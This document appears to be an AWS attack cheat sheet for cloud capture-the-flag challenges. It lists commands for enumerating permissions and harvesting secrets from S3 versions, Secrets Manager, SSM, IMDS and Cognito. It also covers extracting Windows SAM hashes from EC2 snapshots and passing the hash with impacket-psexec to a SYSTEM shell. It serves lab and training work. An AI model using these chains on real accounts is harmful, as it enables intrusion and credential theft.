# AWS Service Quick Reference

## Identity and permissions

```bash
aws sts get-caller-identity                        # who am I? (always run first)
aws iam list-attached-user-policies --user-name <u>
aws iam list-user-policies --user-name <u>
aws iam get-user-policy --user-name <u> --policy-name <p>
aws iam list-groups-for-user --user-name <u>
aws iam list-roles

# Enumerate all reachable permissions (blind)
python3 enumerate-iam.py --access-key AK... --secret-key SK... [--session-token T...]
```

## STS / temporary credentials

```bash
# Configure with session token (ASIA keys)
# In ~/.aws/credentials:
# [profile]
# aws_access_key_id = ASIA...
# aws_secret_access_key = ...
# aws_session_token = ...
```

## S3

```bash
aws s3 ls                                          # list all buckets
aws s3 ls s3://<bucket>/                           # list contents
aws s3 ls s3://<bucket>/ --recursive               # recursive listing

# Versioning — always check for deleted objects
aws s3api list-object-versions --bucket <bucket>
aws s3api get-object --bucket <bucket> --key <file> --version-id <vid> <outfile>

# Download file
aws s3 cp s3://<bucket>/<file> .

# Check bucket policy and ACL
aws s3api get-bucket-policy --bucket <bucket>
aws s3api get-bucket-acl --bucket <bucket>
```

Deleted CSV files containing credentials are a common chain link.

## Secrets Manager

```bash
aws secretsmanager list-secrets
aws secretsmanager describe-secret --secret-id <name>
aws secretsmanager get-secret-value --secret-id <name>

# Multiple versions — common in challenges
aws secretsmanager list-secret-version-ids --secret-id <name>
aws secretsmanager get-secret-value --secret-id <name> --version-id <id>
```

## KMS

```bash
aws kms list-keys
aws kms list-aliases
aws kms describe-key --key-id <key-id>

# Decrypt (input must be raw binary, not base64)
aws kms decrypt --ciphertext-blob fileb://./encrypted.bin --key-id <key-id>
# Decode plaintext from response:
echo "<base64>" | base64 -d > plaintext.ps1

# file <blob>: "ASCII text" means base64, decode it first; raw ciphertext has no dependable magic
# Test encryption:
echo test | aws kms encrypt --key-id <key-id> --plaintext fileb:///dev/stdin
```

**Note**: the decrypted PS1 often embeds the next set of IAM credentials directly as hardcoded variables.

## EC2 / Snapshots

```bash
aws ec2 describe-instances
aws ec2 describe-instances --query 'Reservations[].Instances[].{ID:InstanceId,IP:PublicIpAddress,Platform:Platform,Role:IamInstanceProfile}'

# Snapshots owned by current account
ACCT=$(aws sts get-caller-identity --query Account --output text)
aws ec2 describe-snapshots --filters Name=owner-id,Values=$ACCT

# Download snapshot with dsnap
pip install dsnap
dsnap list
dsnap get <snap-id>        # outputs <snap-id>.img

# Mount image
guestfish -a <snap-id>.img
><fs> run; list-filesystems; mount /dev/sda1 /; ll /
```

```bash
# Inspect
file <snap-id>.img         # identifies filesystem (DOS/MBR, NTFS, etc.)

# Mount with guestfish
guestfish -a <snap-id>.img
><fs> run
><fs> list-filesystems
><fs> mount /dev/sda1 /
><fs> ll /
><fs> ll /WindowsImageBackup/          # Windows backup drive
><fs> copy-out '/WindowsImageBackup/<host>/Backup <date>/file.vhdx' /root/
```

**VHDX chain (Windows backup snapshots):**

```bash
# Mount the extracted VHDX
guestfish -a file.vhdx
><fs> run
><fs> list-filesystems   # usually /dev/sda2
><fs> mount /dev/sda2 /
><fs> ll /Windows/System32/config    # find SAM + SYSTEM
><fs> copy-out /Windows/System32/config/SAM /root/
><fs> copy-out /Windows/System32/config/SYSTEM /root/
```

**Hash extraction**: use **Mimikatz from Windows** (`lsadump::sam /system:... /sam:...`) or `impacket-secretsdump -sam SAM -system SYSTEM LOCAL`. `samdump2` returns blank hashes on Windows 10 1607+ / Server 2016+ (AES-encrypted SAM; samdump2 only handles RC4).

**Pass-the-hash after extraction:**
```bash
impacket-psexec -hashes :<NTLM_hash> Administrator@<public-ip>
# → SYSTEM shell → query IMDS for next credentials
```

## IMDS (from inside EC2)

IMDSv2 is the default for new EC2 launches since 2024-03; try token-first flow first, fall back to v1 only if `HttpTokens=optional`.

```bash
# IMDSv2 (token-first, default on modern instances)
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>
# Save AccessKeyId + SecretAccessKey + Token to ~/.aws/credentials

# Legacy IMDSv1 (direct GET; older AMIs, SSRF-friendly)
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/<role-name>
```

**IMDS credentials are temporary (ASIA prefix for AWS)** — always save the Token field too.

## Directory Service (DS) + WorkDocs

```bash
aws ds describe-directories                        # find directory-id

# WorkDocs — enumerate document activity
# Enumerate document activity — reveals document IDs and names
aws workdocs describe-activities --organization-id <dir-id>
# Get document metadata (includes presigned download URLs)
aws workdocs get-document --document-id <doc-id>
# Grab LARGE thumbnail URL and curl it to download as PNG
curl '<LARGE_url_from_response>' --output document.png
```

## SSM Parameter Store

```bash
aws ssm describe-parameters
aws ssm get-parameter --name <name>
aws ssm get-parameters-by-path --path / --recursive --with-decryption
```

## AWS Cognito Identity Pools — unauthenticated credentials

Cognito Identity Pools issue temporary AWS credentials. If a pool allows unauthenticated identities, the pool ID itself can become the next credential source.

```bash
# With current AWS credentials, if permission enumeration found list/describe access:
aws cognito-identity list-identity-pools --max-results 60
aws cognito-identity describe-identity-pool --identity-pool-id <region:uuid>

# With a known identity pool ID from app config or source code:
IDENTITY_ID=$(aws cognito-identity get-id \
  --identity-pool-id <region:uuid> \
  --no-sign-request \
  --query 'IdentityId' --output text)
aws cognito-identity get-credentials-for-identity \
  --identity-id "$IDENTITY_ID" \
  --no-sign-request
```

**CTF pattern:** `AllowUnauthenticatedIdentities: true` plus an over-permissive unauth role gives a fresh AWS credential set.

## AWS DynamoDB — table enumeration and scanning

```bash
aws dynamodb list-tables
aws dynamodb describe-table --table-name <table>
aws dynamodb scan --table-name <table> --limit 25
```

**CTF pattern:** Tables often contain credentials, Lambda configuration data, user records, or flag fragments.

## AWS SQS — queue enumeration and message retrieval

```bash
aws sqs list-queues
aws sqs get-queue-attributes --queue-url <url> --attribute-names All
aws sqs receive-message --queue-url <url> --max-number-of-messages 10 --visibility-timeout 0
```

**CTF pattern:** Queues and dead-letter queues often contain service-to-service tokens, job payloads, or flag fragments.

## AWS ECS — task definition secrets

```bash
aws ecs list-clusters
aws ecs list-task-definitions
aws ecs describe-task-definition --task-definition <family:revision>
```

**CTF pattern:** Task definitions expose environment variables, Secrets Manager references, image names, and IAM role assignments.

## AWS API Gateway — API and key discovery

```bash
aws apigateway get-rest-apis
aws apigatewayv2 get-apis
aws apigateway get-api-keys
aws apigateway get-api-key --api-key <id> --include-value
```

**CTF pattern:** API names, stages, Lambda integrations, and leaked API key values often identify the next web/API target.

## AWS CloudTrail — activity-log pivots

```bash
aws cloudtrail describe-trails
aws cloudtrail lookup-events --max-results 50
aws cloudtrail lookup-events \
  --lookup-attributes AttributeKey=EventName,AttributeValue=AssumeRole \
  --max-results 50
```

**CTF pattern:** Activity logs reveal prior `AssumeRole`, `GetSecretValue`, `Decrypt`, and service-discovery calls that point to the intended chain.
